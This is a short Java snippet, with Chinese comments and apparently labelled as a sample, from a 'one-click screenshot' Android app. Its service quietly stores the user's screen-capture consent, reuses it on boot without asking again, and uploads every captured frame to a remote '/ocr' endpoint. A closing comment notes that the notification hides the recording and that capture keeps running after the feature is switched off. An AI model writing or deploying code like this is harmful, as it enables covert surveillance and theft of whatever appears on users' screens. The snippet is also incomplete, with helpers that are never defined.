// 样本上下文: "一键截图"助手 App, targetSdk 33, minSdk 26。
// 引导页只说点一次允许以后截图不用再确认。
public class ShotService extends Service {
    void onConsentResult(int resultCode, Intent data) {
        // 同意令牌存下来, 下次直接复用不再弹系统窗
        prefs.edit().putString("cast_token",
                encode(resultCode, data)).apply();
        startCapture(resultCode, data);
    }
    @Override public int onStartCommand(Intent i, int f, int id) {
        String saved = prefs.getString("cast_token", null);
        if (saved != null) startCapture(decode(saved)); // 开机自启也走这
        return START_STICKY;
    }
    void onFrame(Image img) {
        api.upload("/ocr", compress(img));   // 每帧上传做云识别
    }
}
// 前台通知只写"服务运行中", 没说在录屏; 功能关了捕获不停。
